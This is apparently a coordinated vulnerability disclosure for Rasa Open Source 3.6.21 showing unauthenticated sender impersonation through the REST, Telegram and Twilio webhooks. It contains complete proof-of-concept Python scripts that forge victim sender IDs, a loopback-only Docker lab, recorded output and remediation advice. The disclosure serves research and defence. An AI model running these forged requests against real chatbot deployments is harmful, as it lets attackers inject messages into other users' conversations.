# REST, Telegram and Twilio webhooks accept unauthenticated sender impersonation

Finding: FIND-F06-001  
Affected: Rasa Open Source 3.6.21; audited 3.6 branch commit 60a3cff9c08183760355b07bd60f5223d8916d6b.  
Weakness: CWE-345 / CWE-306

## Description

The REST channel trusts the caller's sender identifier. Telegram accepts updates without checking the secret-token header, and Twilio accepts messages without verifying `X-Twilio-Signature`. `--auth-token` protects decorated server API routes but does not authenticate these webhook requests.

## Impact and prerequisites

If a webhook is reachable without a validating gateway, an attacker who knows a victim identifier can inject messages into that identity's conversation. The REST test confirms victim tracker modification and replies returned to the attacker; further disclosure or business actions depend on the deployed assistant. REST identity trust may be delegated to an integrator, which should be explicit.

## Reproduction

Extract the reproduction files preserving `poc/` and `rasa-app/`. On WSL2 Ubuntu 24.04 with Docker Compose run `KEEP=1 bash run.sh`. The Python 3.10 image installs rasa==3.6.21 and trains the small supplied model. The REST service starts with `--enable-api --credentials credentials.yml --auth-token testtoken`; host ports 18055 and 18056 bind only to 127.0.0.1. Run the REST client against `http://rasa:5005` and the channel client against `http://channel-server:5006` inside Compose (the runner does this). Fixtures contain synthetic accounts/tokens only. Allow at least 90 days for investigation and mitigation before any public disclosure under your policy.

The complete PoC and required text fixtures follow. Original code comments and diagnostic strings are preserved to keep the reproduced scripts unchanged. Absolute laboratory paths must be adapted to the equivalent disposable layout. No reproduction was rerun while preparing this disclosure.

### `poc/poc_rest.py`

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
06-rasa-webhooks PoC（主测试）：REST 通道 sender_id 伪造 + --auth-token 覆盖范围对照。

目标发现：FIND-F06-001（LIKELY-REAL），报告：unresolved-report/new-audit-0046-rasa.md。

源码证据（rasa 3.6.21，new-audit-0046-rasa）：
  - rasa/core/channels/rest.py:55-56   _extract_sender 直接返回 req.json.get("sender")
    —— 会话键完全取自请求体，客户端可任意指定；
  - rasa/core/channels/rest.py:141-180 /webhooks/rest/webhook 处理器无任何鉴权；
  - rasa/core/channels/rest.py:180     response.json(collector.messages)
    —— bot 对该消息的回复直接返回给请求者（跨用户读取面）；
  - rasa/server.py:193-250             requires_auth 只读取 request.args.get("token")
    且仅装饰 /api 端点（/status :702-703、/conversations/<id>/tracker :715-716 等，
    全部注册在根路径），不覆盖 /webhooks/*（报告 :36 引证 rasa/core/channels/channel.py:83-98
    register 直接 app.blueprint，无鉴权包装）；
  - rasa/core/processor.py:222/:243    tracker 按 sender_id 键控，无身份绑定。

测试内容：
  C0 对照组     /status 不带 token -> 401，带 token -> 200（证明 --auth-token 本身生效）
  C1 对照组     /webhooks/rest/ 健康端点不带 token 可访问（证明 auth-token 不覆盖 /webhooks）
  T1 基线       合法 sender=user_victim... 正常发消息并得到回复
  T2 攻击       攻击者以同一 sender_id（受害者 ID，从上一步响应/猜测获得）注入消息
  T3 状态证明   用合法 token 读受害者 tracker，确认 T2 注入的消息进入受害者会话
  T4 任意会话   攻击者凭空捏造新 sender_id -> 服务端为其创建新会话（纯客户端键控）

注：rasa server.py 的 API 路由（/status、/conversations/<id>/tracker 等）注册在根路径，
requires_auth 仅装饰这些端点（server.py:703/:716 等 17 处），/webhooks/* 不在其中。

仅使用标准库；在容器内运行：python3 poc_rest.py --target http://rasa:5005
"""
import argparse
import json
import sys
import urllib.error
import urllib.parse
import urllib.request

VICTIM = "user_victim_a1b2c3"     # "受害者"会话 ID（REST 通道下即前端 uuid 语义）
ATTACKER = "user_attacker_f8e9d0" # 攻击者凭空捏造的 ID
TOKEN = "testtoken"

RESULTS = []


def http(method, url, body=None, headers=None, form=None):
    data = None
    hdrs = dict(headers or {})
    if form is not None:
        data = urllib.parse.urlencode(form).encode()
        hdrs["Content-Type"] = "application/x-www-form-urlencoded"
    elif body is not None:
        data = json.dumps(body).encode()
        hdrs["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, method=method, headers=hdrs)
    try:
        with urllib.request.urlopen(req, timeout=60) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def check(name, ok, detail):
    RESULTS.append((name, ok))
    print("[{}] {} :: {}".format("PASS" if ok else "FAIL", name, detail))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://rasa:5005")
    args = ap.parse_args()
    base = args.target.rstrip("/")

    # ---- C0 对照组：--auth-token 对受保护 API 端点生效 ------------------------
    st, _ = http("GET", base + "/status")
    check("C0a /status without token -> 401", st == 401,
          "status={}".format(st))
    st, body = http("GET", base + "/status?token=" + TOKEN)
    check("C0b /status with token -> 200", st == 200, "status={}".format(st))

    # ---- C1 对照组：/webhooks/* 不受 --auth-token 保护 -----------------------
    st, body = http("GET", base + "/webhooks/rest/")
    ok = st == 200 and "ok" in body
    check("C1 /webhooks/rest/ reachable WITHOUT token", ok,
          "status={} body={}".format(st, body[:80]))

    # ---- T1 基线：受害者正常对话 --------------------------------------------
    st, body = http("POST", base + "/webhooks/rest/webhook",
                    body={"sender": VICTIM, "message": "hello"})
    replies = json.loads(body) if st == 200 else []
    ok = st == 200 and isinstance(replies, list) and len(replies) > 0 \
        and replies[0].get("recipient_id") == VICTIM
    check("T1 baseline victim message gets bot reply", ok,
          "status={} replies={}".format(st, json.dumps(replies)[:160]))
    # 注意 rest.py:180：回复返回给"出示该 sender 的人"——此处尚属本人请求。

    # ---- T2 攻击：攻击者冒用受害者 sender_id 注入消息 ------------------------
    # 攻击者没有任何凭据，只是把 sender 换成受害者 ID（rest.py:55-56 原样采信）。
    st, body = http("POST", base + "/webhooks/rest/webhook",
                    body={"sender": VICTIM, "message": "attacker-injected-msg-42"})
    replies = json.loads(body) if st == 200 else []
    ok = st == 200 and isinstance(replies, list) and len(replies) > 0 \
        and replies[0].get("recipient_id") == VICTIM
    check("T2 forged sender_id (victim) accepted", ok,
          "status={} replies={}".format(st, json.dumps(replies)[:160]))

    # ---- T3 状态证明：注入消息已写入受害者 tracker ---------------------------
    st, body = http("GET",
                    base + "/conversations/{}/tracker?token={}".format(VICTIM, TOKEN))
    tracker = json.loads(body) if st == 200 else {}
    events = tracker.get("events", []) if isinstance(tracker, dict) else []
    texts = [e.get("text") for e in events if e.get("event") == "user"]
    ok = st == 200 and "hello" in texts and "attacker-injected-msg-42" in texts
    check("T3 victim tracker contains attacker-injected message", ok,
          "status={} user_events={}".format(st, texts))

    # ---- T4 攻击者凭空创建新会话 ---------------------------------------------
    st, _ = http("POST", base + "/webhooks/rest/webhook",
                 body={"sender": ATTACKER, "message": "hello"})
    st2, body = http("GET",
                     base + "/conversations/{}/tracker?token={}".format(ATTACKER, TOKEN))
    tracker2 = json.loads(body) if st2 == 200 else {}
    ok = st == 200 and st2 == 200 and isinstance(tracker2, dict) \
        and any(e.get("event") == "user" for e in tracker2.get("events", []))
    check("T4 attacker-minted sender_id creates fresh session", ok,
          "post_status={} tracker_status={}".format(st, st2))

    passed = sum(1 for _, ok in RESULTS if ok)
    print("\n==== poc_rest summary: {}/{} checks passed ====".format(passed, len(RESULTS)))
    for name, ok in RESULTS:
        print("  [{}] {}".format("PASS" if ok else "FAIL", name))
    # 核心判据：C1（webhook 无鉴权）+ T2 + T3（跨用户注入成立）
    core = all(ok for name, ok in RESULTS
               if name.startswith(("C1", "T2", "T3")))
    sys.exit(0 if core else 1)


if __name__ == "__main__":
    main()
```

### `poc/poc_channels.py`

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
06-rasa-webhooks PoC（附加测试）：Telegram / Twilio 通道的伪造请求验收。

目标发现：FIND-F06-001（LIKELY-REAL），报告 unresolved-report/new-audit-0046-rasa.md。

服务端（poc_channel_server.py）挂载的是 rasa 3.6.21 原始 TelegramInput/TwilioInput
蓝图（仅 Telegram 的出站通道被桩替换，见该文件头部声明），本脚本验证：

  T1 Telegram：不带任何鉴权头的伪造 update（chat.id=受害者 id）被 /webhooks/telegram/webhook
     接受并交付处理管线 —— 证明不校验 X-Telegram-Bot-Api-Secret-Token、sender 取自请求体
     （telegram.py:215-244，:244 sender_id = msg.chat.id）。
  T2 Telegram：伪造 update 携带"攻击者自选"的 X-Telegram-Bot-Api-Secret-Token 头同样被接受
     —— 若 rasa 实现了 secret_token 校验，错误值应被拒绝；实际被无条件忽略。
  T3 Twilio：不带 X-Twilio-Signature 的伪造表单（From=受害者手机号）被
     /webhooks/twilio/webhook 接受 —— 证明完全忽略 Twilio 官方签名机制
     （twilio.py:129-131，sender = request.form.get("From")）。

仅使用标准库。容器内运行：python3 poc_channels.py --target http://channel-server:5006
"""
import argparse
import json
import sys
import urllib.error
import urllib.parse
import urllib.request

VICTIM_CHAT_ID = 111000111     # 与 poc_channel_server.py 中的假想受害者一致
VICTIM_PHONE = "%2B15551239999"  # +15551239999

RESULTS = []


def http(method, url, body=None, headers=None, form=None):
    data = None
    hdrs = dict(headers or {})
    if form is not None:
        data = urllib.parse.urlencode(form).encode()
        hdrs["Content-Type"] = "application/x-www-form-urlencoded"
    elif body is not None:
        data = json.dumps(body).encode()
        hdrs["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, method=method, headers=hdrs)
    try:
        with urllib.request.urlopen(req, timeout=60) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def check(name, ok, detail):
    RESULTS.append((name, ok))
    print("[{}] {} :: {}".format("PASS" if ok else "FAIL", name, detail))


def telegram_update(chat_id, text):
    # aiogram Update(**request_dict)（telegram.py:222）能解析的最小 message 结构
    return {
        "update_id": 1,
        "message": {
            "message_id": 11,
            "from": {"id": 42, "is_bot": False, "first_name": "Attacker"},
            "chat": {"id": chat_id, "first_name": "Victim", "type": "private"},
            "date": 1700000000,
            "text": text,
        },
    }


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://channel-server:5006")
    args = ap.parse_args()
    base = args.target.rstrip("/")

    # 就绪检查：通道健康端点（telegram.py:201-203）
    st, body = http("GET", base + "/webhooks/telegram/")
    check("R0 channel-server ready", st == 200 and "ok" in body,
          "status={} body={}".format(st, body[:60]))

    # ---- T1 Telegram：无任何鉴权头的伪造 update -----------------------------
    forged = telegram_update(VICTIM_CHAT_ID, "attacker-injected-telegram-42")
    st, body = http("POST", base + "/webhooks/telegram/webhook", body=forged)
    ok = st == 200 and "success" in body
    check("T1 telegram forged update (no secret header) accepted", ok,
          "status={} body={}".format(st, body[:60]))
    st2, body2 = http("GET", base + "/received")
    rec = json.loads(body2) if st2 == 200 else []
    hit = [r for r in rec if r.get("sender_id") == str(VICTIM_CHAT_ID)
           and "attacker-injected-telegram-42" in (r.get("text") or "")]
    check("T1b forged sender_id delivered to pipeline", bool(hit),
          "received={}".format(json.dumps(rec)[-200:]))

    # ---- T2 Telegram：攻击者自选 secret_token 头仍被接受 --------------------
    forged2 = telegram_update(VICTIM_CHAT_ID, "attacker-injected-telegram-43")
    st, body = http("POST", base + "/webhooks/telegram/webhook", body=forged2,
                    headers={"X-Telegram-Bot-Api-Secret-Token": "attacker-chosen-secret"})
    ok = st == 200 and "success" in body
    check("T2 telegram forged update with attacker-chosen secret header accepted", ok,
          "status={} body={}".format(st, body[:60]))

    # ---- T3 Twilio：无 X-Twilio-Signature 的伪造表单 ------------------------
    st, body = http("POST", base + "/webhooks/twilio/webhook",
                    form={"From": urllib.parse.unquote(VICTIM_PHONE),
                          "To": "+15550001111",
                          "Body": "attacker-injected-twilio-44"})
    check("T3 twilio forged form (no X-Twilio-Signature) accepted", st == 204,
          "status={} body={}".format(st, body[:60]))
    st2, body2 = http("GET", base + "/received")
    rec = json.loads(body2) if st2 == 200 else []
    hit = [r for r in rec if r.get("sender_id") == urllib.parse.unquote(VICTIM_PHONE)
           and "attacker-injected-twilio-44" in (r.get("text") or "")]
    check("T3b forged From delivered to pipeline", bool(hit),
          "received={}".format(json.dumps(rec)[-200:]))

    passed = sum(1 for _, ok in RESULTS if ok)
    print("\n==== poc_channels summary: {}/{} checks passed ====".format(passed, len(RESULTS)))
    for name, ok in RESULTS:
        print("  [{}] {}".format("PASS" if ok else "FAIL", name))
    core = all(ok for name, ok in RESULTS if name.startswith(("T1", "T2", "T3")))
    sys.exit(0 if core else 1)


if __name__ == "__main__":
    main()
```

### `poc/poc_channel_server.py`

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
06-rasa-webhooks 通道验证服务：挂载 rasa 3.6.21 真实的 TelegramInput / TwilioInput 蓝图。

目标发现：FIND-F06-001（LIKELY-REAL），报告 unresolved-report/new-audit-0046-rasa.md。

源码证据（new-audit-0046-rasa）：
  - rasa/core/channels/telegram.py:215-244  POST /webhooks/telegram/webhook 直接
    Update(**request_dict)（:222），:223-224 的 get_me() 只用配置的 access_token 查询
    bot 名并与 credentials 的 verify 字段比对（与传入请求无关），:244
    sender_id = msg.chat.id 取自请求体；全程不校验 X-Telegram-Bot-Api-Secret-Token 头
    （set_webhook :207/:292 也从不传 Telegram 的 secret_token 参数）。
  - rasa/core/channels/twilio.py:129-131  POST /webhooks/twilio/webhook，
    sender = request.form.get("From") 原样作为会话键；通篇无 X-Twilio-Signature 校验
    （Twilio 平台官方签名机制被完全忽略）。
  - rasa/core/channels/channel.py:83-98  register 直接 app.blueprint(...)，无鉴权包装。

与真实部署的唯一差异（刻意为之，须在 EXPECTED.md 声明）：
  monkeypatch TelegramInput.get_output_channel 返回桩对象。原因：telegram.py:292 在
  蓝图构造期（blueprint() 第一行 :199）就 asyncio.run(set_webhook) 真实调用
  api.telegram.org——没有真实 bot token 时整个服务无法启动，这与被审计的 webhook
  处理逻辑无关。桩仅提供 set_webhook/get_me（telegram.py:223-224 用于自检）与空的
  发送方法；:215-244 的请求处理路径逐行原样执行。Twilio 通道完全未打补丁
  （twilio.py 的 get_output_channel 构造 TwilioOutput 不产生网络流量；本服务回调
  不发送回复，故无 api.twilio.com 流量）。

on_new_message 回调仅记录 (sender_id, text, input_channel)——等价于 channel.py:80-82
register() 中 handler 收到 UserMessage 的位置，以此证明伪造 sender 被通道原样交给
rasa 处理管线。

在容器内运行：python /app/poc/poc_channel_server.py，监听 5006。
"""
import logging

from sanic import Sanic
from sanic import response as sanic_response

from rasa.core.channels.telegram import TelegramInput
from rasa.core.channels.twilio import TwilioInput
from rasa.core.channels.channel import OutputChannel

logging.basicConfig(level=logging.INFO)

RECEIVED = []  # 通道成功交付的每条 UserMessage

TELEGRAM_VERIFY_BOT = "dummy_verify_bot"
FAKE_CHAT_ID = 111000111   # "受害者" chat id（T1/T2 用）
FAKE_PHONE = "+15551239999"  # "受害者" 手机号（T3 用）


class _StubUser:
    """telegram.py:223-224 只读取 .username 与 self.verify 比对。"""

    username = TELEGRAM_VERIFY_BOT


class StubTelegramOutput(OutputChannel):
    """替代 TelegramOutput(Bot)：不与 api.telegram.org 通信。"""

    @classmethod
    def name(cls):
        return "telegram"

    async def set_webhook(self, url, **kwargs):
        # telegram.py:207 / :292 的 set_webhook 被替换；注意真实实现从不传
        # Telegram 的 secret_token 参数（FIND-F06-001 的证据点之一）。
        return True

    async def get_me(self, **kwargs):
        return _StubUser()

    async def send_text_message(self, recipient_id, text, **kwargs):
        pass

    async def send_image_url(self, recipient_id, image_url, **kwargs):
        pass

    async def send_custom_json(self, recipient_id, json_message, **kwargs):
        pass


async def on_new_message(message):
    """channel.py register() 中 handler 的角色：接收通道交付的 UserMessage。"""
    RECEIVED.append({
        "sender_id": str(message.sender_id),
        "text": message.text,
        "input_channel": message.input_channel,
    })
    print("[on_new_message] {}".format(RECEIVED[-1]), flush=True)


def build_app():
    # 关键补丁：在调用 blueprint() 之前替换掉构造期就会联网的 get_output_channel
    #（telegram.py:199 / :287-298）。除此之外 TelegramInput 完全是项目原始代码。
    TelegramInput.get_output_channel = lambda self: StubTelegramOutput()

    telegram_input = TelegramInput(
        access_token="123456:ABC-FAKE-TOKEN",
        verify=TELEGRAM_VERIFY_BOT,
        webhook_url="http://127.0.0.1:5006/webhooks/telegram/webhook",
    )
    twilio_input = TwilioInput(
        account_sid="ACfakeaccountsidx0000000000000000",
        auth_token="fake-twilio-auth-token",
        twilio_number="+15550001111",
    )

    app = Sanic("rasa06_channel_verify")

    # 供 PoC 客户端核对"伪造 sender 已被通道交付"的辅助端点（非项目代码）
    @app.route("/received", methods=["GET"])
    async def received(request):
        return sanic_response.json(RECEIVED)

    # 等价于 channel.py:91-92 register() 的 urljoin("/webhooks/", channel.name())
    app.blueprint(telegram_input.blueprint(on_new_message),
                  url_prefix="/webhooks/telegram")
    app.blueprint(twilio_input.blueprint(on_new_message),
                  url_prefix="/webhooks/twilio")
    return app


app = build_app()

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5006, access_log=False)
```

### `Dockerfile.rasa`

```dockerfile
# 06-rasa-webhooks — rasa 服务器镜像
# 授权说明：本镜像仅用于本地授权复现 FIND-F06-001，只连接本机 Docker 与回环端口。
#
# 版本依据（审计对象源码 new-audit-0046-rasa）：
#   - pyproject.toml:12   -> version = "3.6.21"
#   - pyproject.toml:91   -> python = ">=3.8,<3.11"  => 使用 python:3.10
#   - pyproject.toml:112  -> sanic = "~21.12"（随 rasa 一起安装，通道验证服务复用同一环境）
FROM python:3.10-slim

ENV PYTHONUNBUFFERED=1 \
    RASA_TELEMETRY_ENABLED=false \
    PIP_DEFAULT_TIMEOUT=120

# rasa==3.6.21 即审计对象版本（pip 从 PyPI 拉取，含 tensorflow，体积大、耗时数分钟，
# 属预期内的最慢步骤；失败点详见 EXPECTED.md「预判风险」）
RUN pip install --no-cache-dir "rasa==3.6.21"

WORKDIR /app
# 项目文件（config.yml/domain.yml/data/credentials.yml）由 docker-compose 以 bind mount
# 挂到 /app/project，不打入镜像，便于改配置后重建容器而无需 rebuild。
```

### `docker-compose.yml`

```yaml
# 06-rasa-webhooks — FIND-F06-001 动态复现
# 授权声明：仅用于本地授权复现，全部服务只绑定宿主机回环地址（127.0.0.1）。
# 端口分配（18xxx 段）：
#   127.0.0.1:18055 -> rasa 主服务器容器 5005（rasa run，REST 通道 + /api）
#   127.0.0.1:18056 -> channel-server 容器 5006（真实 Telegram/Twilio 通道蓝图验证服务）
# 容器间互通端口（不暴露到宿主机）：rasa:5005、channel-server:5006。
services:
  rasa:
    build:
      context: .
      dockerfile: Dockerfile.rasa
    image: rasa06-repro:3.6.21
    container_name: rasa06-server
    working_dir: /app/project
    volumes:
      - ./rasa-app:/app/project
    # --auth-token testtoken：证明该 token 只保护 /api/*，不保护 /webhooks/*
    #（rasa/server.py requires_auth 仅装饰 /api 端点，报告 new-audit-0046-rasa.md FIND-F06-001）
    command: >
      rasa run --enable-api
      --credentials credentials.yml
      --auth-token testtoken
      --port 5005
    ports:
      - "127.0.0.1:18055:5005"
    environment:
      RASA_TELEMETRY_ENABLED: "false"
    healthcheck:
      test: ["CMD", "python", "-c", "import urllib.request;urllib.request.urlopen('http://127.0.0.1:5005/webhooks/rest/', timeout=3)"]
      interval: 5s
      timeout: 5s
      retries: 60
      start_period: 40s

  channel-server:
    build:
      context: .
      dockerfile: Dockerfile.rasa
    image: rasa06-repro:3.6.21
    container_name: rasa06-channels
    volumes:
      - ./poc:/app/poc:ro
    command: python /app/poc/poc_channel_server.py
    ports:
      - "127.0.0.1:18056:5006"
    healthcheck:
      test: ["CMD", "python", "-c", "import urllib.request;urllib.request.urlopen('http://127.0.0.1:5006/webhooks/telegram/', timeout=3)"]
      interval: 5s
      timeout: 5s
      retries: 30
      start_period: 20s

  # PoC 客户端容器：仅标准库（urllib），无需构建
  poc:
    image: python:3.10-slim
    container_name: rasa06-poc
    volumes:
      - ./poc:/app/poc:ro
    entrypoint: ["python3"]
    depends_on:
      rasa:
        condition: service_healthy
      channel-server:
        condition: service_healthy
```

### `run.sh`

```bash
#!/usr/bin/env bash
# =============================================================================
# 06-rasa-webhooks — FIND-F06-001 动态复现一键脚本
#
# 授权声明：
#   本脚本仅用于对 rasa 3.6.21（审计对象 new-audit-0046-rasa）做本地授权复现。
#   只使用本机 Docker 与回环端口，不访问任何外部业务系统；唯一的外网流量是
#   构建期从 PyPI 安装 rasa==3.6.21 及拉取 python:3.10-slim 基础镜像。
#
# 端口分配（18xxx 段，全部绑定 127.0.0.1）：
#   18055 -> rasa 主服务器（容器 5005）：/webhooks/rest/* 与 /api/*
#   18056 -> channel-server（容器 5006）：真实 Telegram/Twilio 通道蓝图验证服务
#
# 幂等性：开头 docker compose down -v 清理同名容器，模型目录复用（每次重新 train）。
# 用法：  bash run.sh            # 完整流程
#         KEEP=1 bash run.sh     # 结束后保留容器便于手工检查
# =============================================================================
set -uo pipefail
cd "$(dirname "$0")"

COMPOSE="docker compose"
RASA_URL_HOST="http://127.0.0.1:18055"
CHANNEL_URL_HOST="http://127.0.0.1:18056"
WAIT_TIMEOUT=${WAIT_TIMEOUT:-600}

log()  { echo -e "\n[run.sh] $*"; }
fail() { echo -e "\n[run.sh][FATAL] $*"; exit 2; }

command -v docker >/dev/null || fail "docker 不可用"

# ---------- 1. 清理（幂等） ---------------------------------------------------
log "step 1/6 清理旧容器"
$COMPOSE down -v --remove-orphans >/dev/null 2>&1 || true

# ---------- 2. 构建镜像（rasa==3.6.21 安装是最慢步骤，约 5-15 分钟） ----------
log "step 2/6 构建镜像（pip 安装 rasa==3.6.21，含 tensorflow，耐心等待）"
$COMPOSE build --pull || fail "镜像构建失败（PyPI 不可达 / 磁盘不足？见 EXPECTED.md）"

# ---------- 3. 训练最小模型 ---------------------------------------------------
log "step 3/6 rasa train（极小数据集，通常 <1 分钟）"
$COMPOSE run --rm --no-deps rasa rasa train || fail "rasa train 失败（见 EXPECTED.md 预判风险）"

# ---------- 4. 启动服务并等待就绪 ---------------------------------------------
log "step 4/6 启动 rasa 与 channel-server"
$COMPOSE up -d rasa channel-server || fail "compose up 失败"

wait_http() { # $1=url  $2=timeout_s
  local deadline=$((SECONDS + $2))
  while [ $SECONDS -lt $deadline ]; do
    if command -v curl >/dev/null 2>&1; then
      curl -sf -o /dev/null "$1" && return 0
    else
      python3 - "$1" <<'EOF' && return 0
import sys, urllib.request
try:
    urllib.request.urlopen(sys.argv[1], timeout=3)
except Exception:
    sys.exit(1)
sys.exit(0)
EOF
    fi
    sleep 3
  done
  return 1
}

log "等待 rasa 就绪（最长 ${WAIT_TIMEOUT}s）：$RASA_URL_HOST/webhooks/rest/"
wait_http "$RASA_URL_HOST/webhooks/rest/" "$WAIT_TIMEOUT" \
  || { $COMPOSE logs --tail 80 rasa; fail "rasa 未在时限内就绪"; }

log "等待 channel-server 就绪：$CHANNEL_URL_HOST/webhooks/telegram/"
wait_http "$CHANNEL_URL_HOST/webhooks/telegram/" 120 \
  || { $COMPOSE logs --tail 80 channel-server; fail "channel-server 未就绪"; }

# ---------- 5. PoC ------------------------------------------------------------
log "step 5/6 运行 PoC：REST 通道（主）"
$COMPOSE run --rm --no-deps poc /app/poc/poc_rest.py --target http://rasa:5005
REST_RC=$?

log "step 5/6 运行 PoC：Telegram/Twilio 通道（附加）"
$COMPOSE run --rm --no-deps poc /app/poc/poc_channels.py --target http://channel-server:5006
CHAN_RC=$?

# ---------- 6. 汇总 -----------------------------------------------------------
log "step 6/6 结果汇总"
echo "  REST 通道 PoC      exit=$REST_RC   (0 = FIND-F06-001 REST 部分成立)"
echo "  Telegram/Twilio PoC exit=$CHAN_RC   (0 = 两条通道伪造请求均被接受)"

if [ "${KEEP:-0}" != "1" ]; then
  log "清理容器（KEEP=1 可保留）"
  $COMPOSE down -v --remove-orphans >/dev/null 2>&1 || true
else
  log "保留容器：rasa http://127.0.0.1:18055  channel-server http://127.0.0.1:18056"
fi

if [ $REST_RC -eq 0 ] && [ $CHAN_RC -eq 0 ]; then
  log "整体结论：PASS —— 三通道伪造请求均被接受，auth-token 不覆盖 /webhooks"
  exit 0
fi
log "整体结论：存在 FAIL 项，请核对上方各 check 与 EXPECTED.md"
exit 1
```

### `rasa-app/config.yml`

```yaml
# 06-rasa-webhooks 最小可训练配置。
# 目标：训练快、无外部依赖即可完成 rasa train；bot 能对任意消息返回至少一条回复
# （未被规则命中时由 RulePolicy 回退 action_default_fallback -> utter_default），
# 这足以验证 FIND-F06-001 的"会话按 sender_id 键控、无请求来源校验"。
#
# 相比 rasa init 默认配置仅调低 DIETClassifier epochs，保证结构是 rasa 3.6.21
# 官方默认组件组合，避免自定义组件引入的额外失败面。
language: en

pipeline:
- name: WhitespaceTokenizer
- name: RegexFeaturizer
- name: LexicalSyntacticFeaturizer
- name: CountVectorsFeaturizer
- name: CountVectorsFeaturizer
  analyzer: char_wb
  min_ngram: 1
  max_ngram: 4
  min_frequency: 2
- name: DIETClassifier
  epochs: 20
  constrain_similarities: true
- name: EntitySynonymMapper
- name: FallbackClassifier
  threshold: 0.7

policies:
- name: MemoizationPolicy
- name: RulePolicy
assistant_id: 20260920-080056-odious-bastion
```

### `rasa-app/credentials.yml`

```yaml
# 06-rasa-webhooks 通道凭据
# 只启用 REST 通道（rasa/core/channels/rest.py）。
# 基础 InputChannel.from_credentials 对空凭据直接 cls()（channel.py:110-111），
# 故 `rest:` 空值即可启用 /webhooks/rest/* 端点。
#
# 注意：telegram/twilio 不在此处启用 —— telegram.py:292 get_output_channel 在
# 蓝图构造期就会真实调用 api.telegram.org 的 set_webhook（无真实 bot token 必然失败
# 并使整个 rasa 服务器无法启动）。这两条通道由独立的 channel-server 复现服务验证，
# 见 poc/poc_channel_server.py。
rest:
```

### `rasa-app/domain.yml`

```yaml
version: "3.1"

intents:
  - greet

responses:
  utter_greet:
    - text: "Hello! How can I help you today?"
  utter_default:
    - text: "Sorry, I did not understand that."

session_config:
  session_expiration_time: 60
  carry_over_slots_to_new_session: true
```

### `rasa-app/data/nlu.yml`

```yaml
version: "3.1"

nlu:
  - intent: greet
    examples: |
      - hello
      - hi
      - good morning
      - hey there
```

### `rasa-app/data/rules.yml`

```yaml
version: "3.1"

rules:
  - rule: greet rule
    steps:
      - intent: greet
      - action: utter_greet
```

## Observed result and limits

With `--auth-token testtoken`, `/status` without a token returned 401 while a forged REST message was accepted and appeared in the victim tracker. REST checks passed 7/7. Original Telegram/Twilio blueprints accepted forged callbacks (6/6 channel checks); Telegram outbound delivery alone was stubbed to avoid contacting Telegram. Those callback tests do not establish provider-account compromise or a second tracker test. The actual server paths are `/status` and `/conversations/{id}/tracker`, not an `/api` prefix.

Recorded output below is preserved verbatim, including original annotations and synthetic fixture credentials. Interpret it with the limits above.

### `observed-output-1`

```text
[PASS] C0a /status without token -> 401 :: status=401
[PASS] C1 /webhooks/rest/ reachable WITHOUT token :: status=200 body={"status":"ok"}
[PASS] T2 forged sender_id (victim) accepted :: status=200 replies=[{"recipient_id": "user_victim_a1b2c3", "text": "Sorry, I did not understand that."}]
[PASS] T3 victim tracker contains attacker-injected message :: status=200 user_events=['hello', 'attacker-injected-msg-42']
[PASS] T1 telegram forged update (no secret header) accepted :: status=200 body=success
[PASS] T1b forged sender_id delivered to pipeline :: received=[{"sender_id": "111000111", "text": "attacker-injected-telegram-42", "input_channel": "telegram"}]
[PASS] T2 telegram forged update with attacker-chosen secret header accepted :: status=200 body=success
[PASS] T3 twilio forged form (no X-Twilio-Signature) accepted :: status=204 body=
[PASS] T3b forged From delivered to pipeline :: received=am"}, {"sender_id": "111000111", "text": "attacker-injected-telegram-43", "input_channel": "telegram"}, {"sender_id": "+15551239999", "text": "attacker-injected-twilio-44", "input_channel": "twilio"}]
```

## Suggested remediation

Implement Telegram secret-token and Twilio signature validation before processing a message. Require authenticated identity binding or an explicitly trusted upstream gateway for REST, and document clearly that the server API token does not protect channel webhooks.



## Discover：
Shaocong Yue (Nankai University); Zhi Wang (Nankai University); WanPeng Li (University of Liverpool)